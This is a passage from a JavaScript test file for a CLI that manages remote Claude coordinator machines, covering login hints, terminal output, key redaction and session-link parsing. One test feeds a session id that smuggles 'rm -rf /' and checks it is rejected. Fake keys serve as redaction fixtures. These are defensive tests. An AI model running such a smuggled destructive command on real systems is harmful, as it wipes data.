  await main(['stop', 'provider-b:boss'], { provider, env: {}, out: () => {} });
  assert.deepEqual(deleted, [['provider-b', 'b1']]);
});

// With more than one provider configured a bare `coordinator login NAME` can be ambiguous, so the printed
// next step must carry the provider (start prints primary:name; ls/status print the row's provider:name).
const twoProviders = (f, pane = '') => {
  const instabox = createFakeProvider({ FAKE_API_KEY: 'k' }, { name: 'instabox' });
  const boat = createFakeProvider({ FAKE_API_KEY: 'k' }, { name: 'boat' });
  const boxes = new Map();
  for (const p of [instabox, boat]) {
    p.create = async (opts) => {
      p.log.create.push(opts);
      const sbx = { id: `${p.name}-machine`, name: opts.name, home: '/data/home',
        files: { write: async (path, data) => p.log.writes.push({ p: path, d: String(data) }) },
        commands: { run: async (cmd) => ({ stdout: /printf %s/.test(cmd) ? '/data/home' : /auth status/.test(cmd) ? NOT_YET : /capture-pane/.test(cmd) ? pane : '', stderr: '', exitCode: 0 }) } };
      boxes.set(sbx.id, sbx);
      p.machines.set(sbx.id, { id: sbx.id, name: sbx.name, labels: opts.labels, state: 'running', startedAt: Date.now() });
      return sbx;
    };
    p.connect = async (id) => boxes.get(id);
    p.list = async () => [...p.machines.values()];
  }
  f.deps.provider = combine([instabox, boat]);
  return { instabox, boat, boxes };
};
const SIGNIN_PANE = '  ⎿  Not logged in · Please run /login';

test('start prints a provider-qualified login command when multiple providers are configured', async () => {
  const f = fixture();
  twoProviders(f);
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--json'], f.deps);
  assert.equal(JSON.parse(f.log.out[0]).next, 'cloudycloud coordinator login instabox:boss');

  const g = fixture();
  twoProviders(g);
  g.deps.ui = tty();
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], g.deps);
  const text = plainText(g.log.out.join('\n'));
  assert.match(text, /Sign in\s+cloudycloud coordinator login instabox:boss/);
  assert.match(text, /Next: cloudycloud coordinator login instabox:boss/);
  assert.doesNotMatch(text, /login boss\b/);

  const h = fixture();
  twoProviders(h);
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], h.deps);
  assert.match(h.log.out.join('\n'), /Sign in to Claude on it:\n {2}cloudycloud coordinator login instabox:boss/);
});

test('status and ls print a provider-qualified login command when multiple providers are configured', async () => {
  const f = fixture();
  const { boat, boxes } = twoProviders(f);
  const bsbx = { id: 'boat-1', name: 'coord-boss', home: '/data/home', files: { write: async () => {} },
    commands: { run: async (cmd) => ({ stdout: /capture-pane/.test(cmd) ? SIGNIN_PANE : '', stderr: '', exitCode: 0 }) } };
  boxes.set('boat-1', bsbx);
  boat.machines.set('boat-1', { id: 'boat-1', name: 'coord-boss', labels: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss', install: f.iid }, state: 'running', startedAt: Date.now() });
  await main(['status', 'boss', '--json'], f.deps);
  assert.equal(JSON.parse(f.log.out[0]).next, 'cloudycloud coordinator login boat:boss');
  await main(['status', 'boat:boss'], f.deps); // an already-qualified selector stays qualified
  assert.match(f.log.out.at(-1), /Next: cloudycloud coordinator login boat:boss/);

  const g = fixture();
  const { boat: gboat, boxes: gboxes } = twoProviders(g);
  gboxes.set('boat-1', bsbx);
  gboat.machines.set('boat-1', { id: 'boat-1', name: 'coord-boss', labels: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss', install: g.iid }, state: 'running', startedAt: Date.now() });
  g.deps.ui = tty();
  await main(['ls'], g.deps);
  assert.match(plainText(g.log.out.join('\n')), /Next: cloudycloud coordinator login boat:boss/);
});

test('attach off a terminal prints the cloudycloud attach command', async () => {
  const f = fixture({ machines: [{ sandboxId: 'm1', name: 'coord-a', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } }] });
  await main(['attach', 'a'], f.deps);
  assert.equal(f.log.out[0], 'cloudycloud coordinator attach a');
  assert.doesNotMatch(f.log.out.join('\n'), /instabox|tmux/);
});

test('terminal control characters and key-shaped text are removed from displayed values', () => {
  assert.equal(safeText('a\x1b[2Jb\tc\r'), 'ab c');
  assert.equal(safeText('a\u202eb\u2066c'), 'abc');
  assert.equal(redact('HTTP 401 ibk_FAKEKEY123 sk-ant-test123'), 'HTTP 401 [redacted] [redacted]');
});

test('the command line never prints a key-shaped value from an error', () => {
  const home = mkdtempSync(join(tmpdir(), 'cc-coord-redact-'));
  const r = spawnSync(process.execPath, [resolve('src/coordinator.mjs'), 'start', 'boss', '--repo', 'https://github.com/o/r', '--task-file', '/nonexistent/GH_TOKEN=supersecret99'],
    { encoding: 'utf8', env: { PATH: process.env.PATH, HOME: home, INSTABOX_API_KEY: IBK } });
  assert.equal(r.status, 1);
  assert.match(r.stderr, /ENOENT/);
  assert.doesNotMatch(r.stderr, /supersecret99/);
});

test('ls strips control characters from names and stacks records in a narrow terminal', async () => {
  const m = { sandboxId: 'm1', name: 'coord-a', state: 'running', startedAt: '2026-01-02T03:04:05Z', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a\x1b[2J\nforged' } };
  const f = fixture({ machines: [m] });
  await main(['ls'], f.deps);
  assert.match(f.log.out[1], /^a forged\trunning\t/);
  assert.doesNotMatch(f.log.out.join(''), /\x1b/);
  f.log.out.length = 0;
  f.deps.ui = makeUi({ tty: true, env: { TERM: 'xterm' }, cols: 24 });
  await main(['ls'], f.deps);
  assert.match(f.log.out.join('\n').replace(/\x1b\[[0-9;]*m/g, ''), /a forged \[running\]\n {4}Machine: coord-a\n {4}Created: 2026-01-02T03:04:05\.000Z/);
});

test('empty list on a terminal points to image or start; piped output stays "No coordinators."', async () => {
  for (const snapshot of ['', 'sn_1']) {
    const f = fixture({ snapshot });
    f.deps.ui = makeUi({ tty: true, env: { TERM: 'xterm' }, cols: 80 });
    await main(['ls'], f.deps);
    const text = f.log.out.join('\n');
    assert.match(text, /No coordinators yet/);
    assert.ok(text.includes('cloudycloud cloud'));
    f.log.out.length = 0;
    f.deps.ui = makeUi({ tty: false });
    await main(['ls'], f.deps);
    assert.deepEqual(f.log.out, ['No coordinators.']);
  }
});

test('progress goes only to an interactive stderr and never contains keys', async () => {
  for (const isTTY of [true, false]) {
    const f = fixture();
    const progress = [];
    f.deps.stderr = { isTTY, write: (x) => progress.push(x) };
    await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
    assert.equal(progress.length, isTTY ? 4 : 0);
    if (isTTY) assert.match(progress.join(''), /Creating[\s\S]*Connecting[\s\S]*Cloning[\s\S]*Starting/);
    for (const key of [IBK, TOK, PROV]) assert.ok(!progress.join('').includes(key));
  }
});

test('launcher: coordinator goes to the script; plain cloudycloud still starts claude', () => {
  const dir = mkdtempSync(join(tmpdir(), 'cc-coord-l-'));
  const stub = join(dir, 'claude');
  writeFileSync(stub, `#!/bin/sh\nprintf '%s\\n' "$@" > "${dir}/argv"\n`);
  chmodSync(stub, 0o755);
  const cfg = join(dir, 'env');
  writeFileSync(cfg, `INSTABOX_API_KEY=${IBK}\nCLAUDE_CODE_OAUTH_TOKEN=${TOK}\n`);
  const env = { PATH: `${dir}:${process.env.PATH}`, HOME: dir, CLOUDY_CLOUD_CONFIG: cfg };
  const sh = (args, extra = {}) => spawnSync('/bin/sh', [resolve('bin/cloudy-cloud'), ...args], { cwd: dir, env: { ...env, ...extra }, encoding: 'utf8' });
  const r = sh(['coordinator']);
  assert.equal(r.status, 1);
  assert.match(r.stderr, /Usage: cloudycloud coordinator/);
  assert.ok(!existsSync(join(dir, 'argv')));
  assert.equal(sh([]).status, 0);
  const plain = readFileSync(join(dir, 'argv'), 'utf8');
  assert.ok(!/cloud coordinator/.test(plain));
  sh(['--remote-control', 'boss'], { CLOUDY_CLOUD_COORDINATOR: '1' });
  const coord = readFileSync(join(dir, 'argv'), 'utf8');
  assert.match(coord, /holds placeholders for the Instabox key.*not the real keys/);
  assert.doesNotMatch(coord, /real Instabox key/);
  assert.match(coord, /--remote-control\nboss/);
});

test('tmux is installed after refreshing package lists (Instabox images ship without them)', async () => {
  const src = (await import('node:fs')).readFileSync(new URL('../src/coordinator.mjs', import.meta.url), 'utf8');
  assert.match(src, /apt-get update[^\n]*&&[^\n]*apt-get install -y[^\n]*tmux/);
});

test('start uploads the laptop cloudycloud as a bundle and never clones the tool from GitHub', async () => {
  const f = fixture();
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  const w = f.log.writes.find((x) => x.p === '/data/home/cloudy-cloud.bundle');
  assert.ok(w && w.d.length > 0, 'bundle uploaded');
  const i = f.log.cmds.findIndex((c) => /git init -q cloudy-cloud/.test(c) && /git fetch -q \/data\/home\/cloudy-cloud\.bundle refs\/cc-keep\//.test(c) && /checkout -q --detach/.test(c) && /npm install/.test(c));
  assert.ok(i > -1, 'recreated from the bundle');
  assert.ok(f.log.cmds.findIndex((c) => c.includes('gh auth setup-git')) < i);
  const clones = f.log.cmds.filter((c) => /git clone/.test(c));
  assert.equal(clones.length, 1, 'only the work repo is cloned');
  assert.match(clones[0], /github\.com\/o\/r/);
});


test('image and start refuse a provider without snapshots, before creating anything', async () => {
  const provider = createFakeProvider({ FAKE_API_KEY: 'k' }, { hasSnapshots: false });
  const env = { FAKE_API_KEY: 'k', CLOUDY_CLOUD_COORDINATOR_SNAPSHOT: 'sn_1' };
  for (const args of [['image'], ['image', '--save'], ['start', 'boss', '--repo', 'https://github.com/o/r']]) {
    await assert.rejects(main(args, { provider, env, out: () => {} }), (e) => {
      assert.equal(e.message, 'Provider fake has no snapshots, which coordinators need.');
      assert.ok(e.next, 'the refusal carries a Next');
      return true;
    }, args.join(' '));
  }
  assert.equal(provider.log.create.length, 0);
  assert.equal(provider.log.list.length, 0);
});

test('image and start refuse when CLOUDY_CLOUD_EGRESS_ALLOW is set, before creating anything', async () => {
  const provider = createFakeProvider({ FAKE_API_KEY: 'k' }, {});
  const env = { FAKE_API_KEY: 'k', CLOUDY_CLOUD_COORDINATOR_SNAPSHOT: 'sn_1', CLOUDY_CLOUD_EGRESS_ALLOW: 'example.com' };
  for (const args of [['image'], ['image', '--save'], ['start', 'boss', '--repo', 'https://github.com/o/r']]) {
    await assert.rejects(main(args, { provider, env, out: () => {} }), /CLOUDY_CLOUD_EGRESS_ALLOW applies to workers only\./, args.join(' '));
  }
  await assert.rejects(main(['image'], { provider, env: { ...env, CLOUDY_CLOUD_EGRESS_ALLOW: '  ' }, out: () => {} }), /is set but lists no hosts/);
  assert.equal(provider.log.create.length, 0);
});

test('start asks the provider for a never-suspending machine from the snapshot with a server deadline', async () => {
  const provider = createFakeProvider({ FAKE_API_KEY: 'k' }, { hasProxySecrets: false, hasConsentedSecrets: true }); // no proxy secrets: its key goes by value, so no secrets option
  provider.create = async (o) => {
    provider.log.create.push(o);
    return { id: 'm1', name: 'coord-boss', home: '/h', files: { write: async () => {} }, kill: async () => {},
      commands: { run: async () => ({ stdout: '/h', stderr: '', exitCode: 0 }) } };
  };
  const out = [];
  const env = { FAKE_API_KEY: 'k', CLOUDY_CLOUD_COORDINATOR_SNAPSHOT: 'sn_1', CLOUDY_CLOUD_SNAPSHOT_CLEAN: 'sn_1', CLOUDY_CLOUD_CONFIG: join(mkdtempSync(join(tmpdir(), 'cc-dl-')), 'env') };
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], { provider, env, root: resolve('.'), sleep: async () => {}, out: (x) => out.push(x) });
  assert.deepEqual(provider.log.create, [{ image: 'sn_1', name: 'coord-boss', labels: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss', repo: 'o/r', install: installId(env) }, ttlSeconds: 86400, neverSuspend: true, retry: false }]);
  // A fresh coordinator waits for its own Claude sign-in: the piped output says so and names the login command.
  assert.match(out.join('\n'), /Coordinator boss is running on machine coord-boss/);
  assert.match(out.join('\n'), /coordinator login boss/);
  assert.doesNotMatch(out.join('\n'), /fake ssh|runs:|tmux/);
});

// ---- how it looks ----
import { makeUi, cellWidth } from '../src/ui.mjs';
const tty = (env = {}) => makeUi({ tty: true, cols: 80, env: { TERM: 'xterm-256color', LANG: 'en_US.UTF-8', ...env } });
const ANSI = /\u001b\[/;
const plainText = (s) => s.replace(/\u001b\[[0-9;?]*[A-Za-z]/g, '');

test('ui: plain when piped, NO_COLOR, CLICOLOR=0 or TERM=dumb; styled on a colour terminal', () => {
  assert.equal(makeUi({ tty: false, env: { TERM: 'xterm' } }).on, false);
  for (const env of [{ NO_COLOR: '1' }, { CLICOLOR: '0' }, { TERM: 'dumb' }]) assert.equal(tty(env).on, false, JSON.stringify(env));
  assert.equal(tty().on, true);
  assert.ok(!ANSI.test(makeUi({ tty: false }).ok('x', 'y')));
  assert.match(tty().ok('Done', 'detail'), /✔/);
  assert.match(tty({ LANG: 'C' }).ok('Done'), /\[ok\]/); // ASCII marks without UTF-8
});

test('ui: relative times', () => {
  const u = tty(), now = Date.parse('2026-01-01T00:00:00Z');
  assert.equal(u.rel('2026-01-02T00:00:00Z', now), 'in 24h');
  assert.equal(u.rel('2026-01-01T00:45:00Z', now), 'in 45m');
  assert.equal(u.rel('2025-12-31T22:00:00Z', now), '2h ago');
  assert.equal(u.rel('2026-01-05T00:00:00Z', now), 'in 4d');
});

test('ls on a terminal: aligned table, state colours, relative deadline', async () => {
  const f = fixture({ machines: [{ sandboxId: 'm1', name: 'coord-boss', state: 'running', startedAt: new Date(Date.now() - 2 * 3600e3), machine: { deleteAt: new Date(Date.now() + 23 * 3600e3).toISOString() }, metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss' } },
    { sandboxId: 'm2', name: 'coord-a', state: 'stopped', startedAt: new Date(), machine: { deleteAt: new Date(Date.now() + 40 * 3600e3).toISOString() }, metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } }] });
  f.deps.ui = tty();
  await main(['ls'], f.deps);
  const raw = f.log.out.join('\n'), text = plainText(raw);
  assert.match(raw, /\u001b\[32mrunning/); // green
  assert.match(text, /NAME\s+STATE\s+STARTED\s+MACHINE\s+DELETES/);
  assert.match(text, /boss\s+running\s+2h ago\s+coord-boss\s+in 23h/);
  assert.match(text, /a\s+stopped\s+.*coord-a\s+in 40h/);
  assert.doesNotMatch(text, /\d{4}-\d\d-\d\dT/); // the ISO date is only in the TSV
  for (const l of text.split('\n')) assert.ok(l.length <= 80, l);
});

test('start on a terminal: ok with the deadline detail, a Reach it block with a Stop row; --json stays the same', async () => {
  const f = fixture();
  f.deps.ui = tty();
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  const text = plainText(f.log.out.join('\n')), lines = text.split('\n');
  assert.match(lines[0], /^ {2}✔ Coordinator boss is running {2}It never pauses; the server deletes it in 24h\.$/);
  assert.match(text, /Reach it\n {4}Remote Control {3}open claude\.ai\/code or the Claude app, pick "boss"\n {4}Terminal {9}cloudycloud coordinator attach boss\n {4}Stop {13}cloudycloud coordinator stop boss/);
  assert.doesNotMatch(text, /Next: cloudycloud coordinator attach/); // nothing waits: no Next line
  assert.equal((text.match(/coordinator attach boss/g) ?? []).length, 1);
  for (const l of lines) assert.ok(cellWidth(l) <= 80, l);
  const g = fixture();
  g.deps.ui = tty();
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--json'], g.deps);
  assert.deepEqual(JSON.parse(g.log.out.join('\n')), { name: 'boss', machine: 'coord-boss', remoteControlName: 'boss', attach: 'cloudycloud coordinator attach boss', started: true });
});

test('a long note wraps at word boundaries on a terminal — a printed command is never cut', async () => {
  const f = fixture({ snapshot: 'sn_old' });
  delete f.deps.env.CLOUDY_CLOUD_SNAPSHOT_CLEAN; // an image saved before the credential check triggers the forget note
  delete f.deps.note; // exercise the real default: notes go to stderr
  const err = [];
  f.deps.stderr = { isTTY: true, write: (x) => err.push(x) };
  f.deps.ui = tty();
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  const lines = plainText(err.join('')).split('\n').filter((l) => l.trim());
  for (const l of lines) assert.ok(cellWidth(l) <= 80, `line over 80 cells: ${JSON.stringify(l)}`);
  assert.ok(lines.some((l) => l.includes('cloudycloud coordinator image --forget')), err.join(''));
});

test('a top-level coordinator uses the primary provider coordinator configuration', async () => {
  const f = fixture();
  const primary = createFakeProvider({ FAKE_API_KEY: 'k' }, { name: 'self-hosted', hasProxySecrets: false });
  primary.coordinatorEnv = () => ({ fixed: ['CLOUDY_CLOUD_PROVIDER=self-hosted', 'CLOUDY_CLOUD_SELF_HOSTED_LOCAL=1'], names: ['CLOUDY_CLOUD_SELF_HOSTED_SLOTS'] });
  const secondary = createFakeProvider({ FAKE_API_KEY: 'k' }, { name: 'boat', hasProxySecrets: false });
  const sandboxes = new Map();
  for (const p of [primary, secondary]) {
    p.create = async (opts) => {
      p.log.create.push(opts);
      const sbx = { id: `${p.name}-machine`, name: opts.name, home: '/data/home',
        files: { write: async (path, data) => p.log.writes.push({ p: path, d: String(data) }) },
        commands: { run: async (cmd) => ({ stdout: /printf %s/.test(cmd) ? '/data/home' : /auth status/.test(cmd) ? SIGNED_IN : '', stderr: '', exitCode: 0 }) } };
      sandboxes.set(sbx.id, sbx);
      p.machines.set(sbx.id, { id: sbx.id, name: sbx.name, labels: opts.labels, state: 'running', startedAt: Date.now() });
      return sbx;
    };
    p.connect = async (id) => sandboxes.get(id);
    p.list = async () => [...p.machines.values()];
  }
  f.deps.env.CLOUDY_CLOUD_SELF_HOSTED_SLOTS = '4';
  f.deps.provider = combine([primary, secondary]);
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  const config = primary.log.writes.find((w) => w.p.endsWith('/.config/cloudy-cloud/env'))?.d;
  assert.match(config, /^CLOUDY_CLOUD_PROVIDER=self-hosted$/m);
  assert.match(config, /^CLOUDY_CLOUD_SELF_HOSTED_LOCAL=1$/m);
  assert.match(config, /^CLOUDY_CLOUD_SELF_HOSTED_SLOTS=4$/m);

  const g = fixture();
  g.deps.env.OPENAI_API_KEY = 'openai_test_value';
  writeFileSync(g.configFile, 'OPENAI_API_KEY=openai_test_value\n');
  const instabox = createFakeProvider({ FAKE_API_KEY: 'k' }, { name: 'instabox', hasProxySecrets: true });
  instabox.keyName = 'INSTABOX_API_KEY';
  const boat = createFakeProvider({ FAKE_API_KEY: 'k' }, { name: 'boat', hasProxySecrets: false });
  const boxes = new Map();
  for (const p of [instabox, boat]) {
    p.create = async (opts) => {
      p.log.create.push(opts);
      const sbx = { id: `${p.name}-machine`, name: opts.name, home: '/data/home',
        files: { write: async (path, data) => p.log.writes.push({ p: path, d: String(data) }) },
        commands: { run: async (cmd) => ({ stdout: /printf %s/.test(cmd) ? '/data/home' : /auth status/.test(cmd) ? SIGNED_IN : '', stderr: '', exitCode: 0 }) } };
      boxes.set(sbx.id, sbx);
      p.machines.set(sbx.id, { id: sbx.id, name: sbx.name, labels: opts.labels, state: 'running', startedAt: Date.now() });
      return sbx;
    };
    p.connect = async (id) => boxes.get(id);
    p.list = async () => [...p.machines.values()];
  }
  g.deps.provider = combine([instabox, boat]);
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], g.deps);
  const instaboxConfig = instabox.log.writes.find((w) => w.p.endsWith('/.config/cloudy-cloud/env'))?.d;
  assert.doesNotMatch(instaboxConfig, /^OPENAI_API_KEY=/m, 'a fallback provider without proxy secrets must not change the primary secret policy');
});

test('stop and image on a terminal use status lines; piped output has no escapes', async () => {
  const f = fixture({ machines: [{ sandboxId: 'm1', name: 'coord-a', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } }] });
  f.deps.ui = tty();
  await main(['stop', 'a'], f.deps);
  assert.match(plainText(f.log.out.join('\n')), /✔ Deleted coordinator a {2}machine coord-a/);
  const g = fixture();
  g.deps.ui = tty();
  await main(['image'], g.deps);
  assert.match(plainText(g.log.out.join('\n')), /✔ Saved snapshot sn_new/);
  const h = fixture();
  await main(['image'], h.deps); // default ui: stdout is not a terminal under test
  assert.ok(!ANSI.test(h.log.out.join('\n')));
  assert.match(h.log.out.join('\n'), /^Saved snapshot sn_new as CLOUDY_CLOUD_COORDINATOR_SNAPSHOT/); // install.sh checks the saved key, not this line
});

test('a provider that cannot give a coordinator its keys refuses image and start, before creating anything (#41)', async () => {
  const provider = createFakeProvider({ FAKE_API_KEY: 'k' });
  provider.text.coordinatorRefusal = 'Coordinators are not supported on fake yet.';
  for (const args of [['image'], ['start', 'boss', '--repo', 'https://github.com/o/r']]) {
    await assert.rejects(main(args, { provider, env: { FAKE_API_KEY: 'k', CLOUDY_CLOUD_COORDINATOR_SNAPSHOT: 'sn_1' }, out: () => {} }), /^Error: Coordinators are not supported on fake yet\.$/);
  }
  assert.equal(provider.log.create.length, 0);
});

test('the coordinator env file carries the proxy secret names and apt package list', async () => {
  const f = fixture();
  f.deps.env = { ...f.deps.env, CLOUDY_CLOUD_APT_PACKAGES: 'ffmpeg' };
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  const w = f.log.writes.find((x) => x.p === '/data/home/.config/cloudy-cloud/env');
  assert.match(w.d, /^CLOUDY_CLOUD_PROXY_SECRETS=CLOUDY_CLOUD_INSTABOX_API_KEY,CLAUDE_CODE_OAUTH_TOKEN,OPENROUTER_API_KEY$/m);
  assert.match(w.d, /^CLOUDY_CLOUD_APT_PACKAGES=ffmpeg$/m);
});

test('the coordinator env file carries the machine-kind consent, so its nested cloud_agent matches the laptop', async () => {
  const f = fixture();
  f.deps.env = { ...f.deps.env, CLOUDY_CLOUD_ALLOW_MACHINE_KINDS: 'gpu' };
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  assert.match(f.log.writes.find((x) => x.p === '/data/home/.config/cloudy-cloud/env').d, /^CLOUDY_CLOUD_ALLOW_MACHINE_KINDS=gpu$/m);
});

const jsonErr = (f) => { const lines = f.log.out.filter((s) => s.startsWith('{')); assert.equal(lines.length, 1, 'exactly one JSON object'); return JSON.parse(lines[0]).error; };

test('start --json scrubs an exact configured key echoed by the provider, in stdout and the thrown message', async () => {
  const f = fixture();
  const OPAQUE = 'opaqueKEYvalue9f3a77c1d2';
  f.deps.env.INSTABOX_API_KEY = OPAQUE;
  f.deps.sdk.Sandbox.create = async () => { throw new Error(`bad request for key ${OPAQUE}`); };
  await assert.rejects(main(['start', 'boss', '--repo', 'https://github.com/o/r', '--json'], f.deps), (e) => { assert.ok(!e.message.includes(OPAQUE)); return true; });
  assert.ok(!f.log.out.join('\n').includes(OPAQUE));
  assert.ok(jsonErr(f).code);
});

test('start --json prints one error object for argument errors and a missing key', async () => {
  const f = fixture();
  await assert.rejects(main(['start', 'boss', '--repo', 'https://github.com/o/r', '--typo', 'x', '--json'], f.deps), /Unknown argument/);
  const o = jsonErr(f);
  assert.ok(o.code && o.whatHappened && o.likelyCause && o.nextStep && o.tellUser !== undefined || o.whatHappened);
  assert.match(o.whatHappened, /Unknown argument/);
  const g = fixture();
  delete g.deps.env.INSTABOX_API_KEY;
  await assert.rejects(main(['start', 'boss', '--repo', 'https://github.com/o/r', '--json'], g.deps), /setup/);
  assert.match(jsonErr(g).whatHappened, /INSTABOX_API_KEY/);
});

test('start --json prefers a known error code over the message text', async () => {
  for (const code of ['quota_exceeded', 'secret_missing']) {
    const f = fixture();
    f.deps.sdk.Sandbox.create = async () => { throw Object.assign(new Error('plain words'), { code }); };
    await assert.rejects(main(['start', 'boss', '--repo', 'https://github.com/o/r', '--json'], f.deps));
    assert.equal(jsonErr(f).code, code);
  }
});
// ---- #44 and #46 ----
const START = ['start', 'boss', '--repo', 'https://github.com/o/r'];

test('start fails and deletes the machine when the session screen shows a spend limit (#44)', async () => {
  const f = fixture({ pane: "  You've hit your monthly spend limit\n" });
  await assert.rejects(main([...START, '--json'], f.deps), (e) => {
    assert.match(e.message, /monthly spend limit/);
    assert.match(e.message, /Next: /);
    assert.match(e.message, /coordinator stop|coordinator start/);
    return true;
  });
  assert.deepEqual(f.log.killed, ['m_new']);
  assert.equal(f.log.out.length, 1, 'only the error object, no success output');
  assert.ok(JSON.parse(f.log.out[0]).error, 'the one line is the --json error object');
  assert.ok(f.log.cmds.some((c) => /tmux capture-pane/.test(c)));
});

test('start keeps a machine waiting for its first sign-in; an invalid key still fails', async () => {
  // Waiting for the coordinator's own Claude sign-in is a normal state: no delete, and the fix is login.
  const f = fixture({ pane: 'Select login method', auth: [NOT_YET] });
  await main([...START, '--json'], f.deps);
  assert.deepEqual(f.log.killed, []);
  const j = JSON.parse(f.log.out[0]);
  assert.equal(j.started, true);
  assert.equal(j.needsLogin, true);
  assert.equal(j.next, 'cloudycloud coordinator login boss');
  const g = fixture({ pane: 'Invalid API key \u00b7 Fix external API key' });
  await assert.rejects(main(START, g.deps), /Next: /);
  assert.deepEqual(g.log.killed, ['m_new']);
});

test('start keeps the machine when the screen waits on a trust, MCP or Remote Control prompt, and says how to answer it', async () => {
  for (const pane of ['Do you trust the files in this folder?', 'New MCP server found in this project', 'Enable Remote Control? (y/n)']) {
    const f = fixture({ pane });
    await main(START, f.deps);
    assert.deepEqual(f.log.killed, [], pane);
    const text = f.log.out.join('\n');
    assert.match(text, /waiting on a prompt/);
    assert.ok(text.includes(pane), text);
    assert.match(text, /cloudycloud coordinator attach boss/);
    const g = fixture({ pane });
    await main([...START, '--json'], g.deps);
    assert.deepEqual(JSON.parse(g.log.out[0]), { name: 'boss', machine: 'coord-boss', remoteControlName: 'boss', attach: 'cloudycloud coordinator attach boss', started: true, waiting: pane });
  }
});

// The fake machine answers the link command (it names pane_pid) with `link`: the session-file lines of the pane's process tree.
const SID = 'session_01AbCdEfGh23';
const URL_ = `https://claude.ai/code/${SID}`;
const FILE = (id) => `"bridgeSessionId":"${id}"`;
const BLOCK = /[\u2580\u2584\u2588]{3}/;

test('start --json gives remoteControlUrl read from the session file', async () => {
  const f = fixture({ link: FILE(SID) });
  await main([...START, '--json'], f.deps);
  assert.equal(JSON.parse(f.log.out[0]).remoteControlUrl, URL_);
  assert.ok(f.log.cmds.some((c) => /pane_pid/.test(c) && /sessions\/\$f\.json/.test(c)), 'reads the files of the pane process tree only');
});

test('the link comes only from session files, never from the screen text', async () => {
  const f = fixture({ pane: `see ${URL_}\n` });
  await main([...START, '--json'], f.deps);
  assert.equal(JSON.parse(f.log.out[0]).remoteControlUrl, undefined);
});

test('start prints the link as plain text and, on a UTF-8 terminal, the link and a QR code', async () => {
  const f = fixture({ link: FILE(SID) });
  await main(START, f.deps);
  assert.match(f.log.out.join('\n'), new RegExp(`Remote Control: ${URL_}`));
  assert.doesNotMatch(f.log.out.join('\n'), BLOCK);
  const g = fixture({ link: FILE(SID) });
  g.deps.ui = tty();
  await main(START, g.deps);
  assert.ok(g.log.out.join('\n').includes(URL_));
  assert.match(g.log.out.join('\n'), BLOCK, 'a QR code is drawn');
  const h = fixture({ link: FILE(SID) });
  h.deps.ui = tty({ LANG: 'C' });
  await main(START, h.deps);
  assert.ok(h.log.out.join('\n').includes(URL_));
  assert.doesNotMatch(h.log.out.join('\n'), BLOCK, 'ASCII mode keeps just the URL');
});

test('a narrow terminal keeps every line within the width; the URL goes on its own line', async () => {
  const f = fixture({ link: FILE(SID) });
  f.deps.ui = makeUi({ tty: true, cols: 60, env: { TERM: 'xterm-256color', LANG: 'en_US.UTF-8' } });
  await main(START, f.deps);
  for (const l of f.log.out.join('\n').split('\n')) assert.ok(cellWidth(l.replace(/\x1b\[[0-9;]*m/g, '')) <= 60 || l.includes(URL_), l);
  assert.ok(f.log.out.join('\n').includes(URL_));
});

test('ids that are not one plain session id are ignored; start still succeeds and points to status', async () => {
  for (const bad of [FILE('session_x y; rm -rf /'), FILE('session_ab;cd'), FILE(`session_${'A'.repeat(65)}`), `${FILE(SID)}\n${FILE('session_Other99')}`, '']) {
    const f = fixture({ link: bad });
    await main([...START, '--json'], f.deps);
    assert.equal(JSON.parse(f.log.out[0]).remoteControlUrl, undefined, bad);
    const g = fixture({ link: bad });
    await main(START, g.deps);
    assert.match(g.log.out.join('\n'), /coordinator status boss/, bad);
    assert.doesNotMatch(g.log.out.join('\n'), /rm -rf/);
  }
  const same = fixture({ link: `${FILE(SID)}\n${FILE(SID)}` });
  await main([...START, '--json'], same.deps);
  assert.equal(JSON.parse(same.log.out[0]).remoteControlUrl, URL_);
});

test('a link read that fails or times out never fails start or deletes the machine', async () => {
  for (const err of [Object.assign(new Error('timed out'), { exitCode: 124 }), Object.assign(new Error('x'), { code: 'timeout' })]) {
    const f = fixture();
    const orig = f.deps.sdk.Sandbox.create;
    f.deps.sdk.Sandbox.create = async (t, o) => { const sbx = await orig(t, o); const run = sbx.commands.run; sbx.commands.run = async (cmd, ...r) => { if (/pane_pid/.test(cmd)) throw err; return run(cmd, ...r); }; return sbx; };
    await main([...START, '--json'], f.deps);
    assert.deepEqual(f.log.killed, []);
    const j = JSON.parse(f.log.out[0]);
    assert.equal(j.started, true);
    assert.equal(j.screenRead, undefined);
  }
});

test('a prompt that appears while waiting for the link is reported as waiting', async () => {
  const f = fixture();
  let reads = 0;
  const orig = f.deps.sdk.Sandbox.create;
  f.deps.sdk.Sandbox.create = async (t, o) => { const sbx = await orig(t, o); const run = sbx.commands.run; sbx.commands.run = async (cmd, ...r) => { if (/capture-pane/.test(cmd) && ++reads === 2) return { stdout: `${WAIT_LINE}\n  1. Yes\n  2. No\n`, stderr: '', exitCode: 0 }; return run(cmd, ...r); }; return sbx; };
  await main([...START, '--json'], f.deps);
  assert.equal(JSON.parse(f.log.out[0]).waiting, WAIT_LINE);
});

test('status gives the link in json and text; a terminal also draws the QR code', async () => {
  const m = { sandboxId: 'm1', name: 'coord-a', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } };
  const j = fixture({ machines: [m], link: FILE(SID) });
  await main(['status', 'a', '--json'], j.deps);
